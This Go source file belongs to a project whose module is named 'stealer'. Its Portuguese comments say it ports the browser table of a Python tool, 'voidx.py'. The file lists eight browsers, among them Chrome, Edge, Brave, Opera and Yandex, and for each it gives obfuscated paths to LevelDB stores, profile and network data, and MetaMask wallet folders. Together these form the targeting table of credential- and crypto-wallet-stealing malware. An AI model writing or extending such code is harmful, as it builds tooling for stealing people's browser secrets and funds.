package browser

import (
	"os"

	"stealer/internal/obf"
)

// Browser é a linha da tabela browserPaths do voidx.py (GatherAll), 6 colunas
// em [BasePath, ProcName, LevelDBSubpath, ProfileSubpath, NetworkSubpath,
// MetaMaskSubpath]; Name é um rótulo de identificação (não existe no Python).
type Browser struct {
	Name            string
	BasePath        string // coluna 0
	ProcName        string // coluna 1
	LevelDBSubpath  string // coluna 2
	ProfileSubpath  string // coluna 3
	NetworkSubpath  string // coluna 4
	MetaMaskSubpath string // coluna 5
}

// All retorna a tabela browserPaths literal do voidx.py, sem "descobrir" nada.
func All() []Browser {
	local := os.Getenv("LOCALAPPDATA")
	roaming := os.Getenv("APPDATA")
	return []Browser{
		{"Opera GX", roaming + obf.OperaGXPath, obf.OperaExe, obf.LevelDB, "/", obf.Network, obf.MetaMaskPath},
		{"Opera", roaming + obf.OperaPath, obf.OperaExe, obf.LevelDB, "/", obf.Network, obf.MetaMaskPath},
		{"Opera Neon", roaming + obf.OperaNeonPath, obf.OperaExe, obf.LevelDB, "/", obf.Network, obf.MetaMaskPath},
		{"Chrome", local + obf.ChromePath, obf.ChromeExe, obf.LevelDBDefault, obf.ProfileDefault, obf.NetworkDefault, obf.MetaMaskDefault},
		{"Chrome SxS", local + obf.ChromeSxSPath, obf.ChromeExe, obf.LevelDBDefault, obf.ProfileDefault, obf.NetworkDefault, obf.MetaMaskDefault},
		{"Brave", local + obf.BravePath, obf.BraveExe, obf.LevelDBDefault, obf.ProfileDefault, obf.NetworkDefault, obf.MetaMaskDefault},
		{"Yandex", local + obf.YandexPath, obf.YandexExe, obf.LevelDBDefault, obf.ProfileDefault, obf.NetworkDefault, obf.MetaMaskYandex},
		{"Edge", local + obf.EdgePath, obf.EdgeExe, obf.LevelDBDefault, obf.ProfileDefault, obf.NetworkDefault, obf.MetaMaskDefault},
	}
}
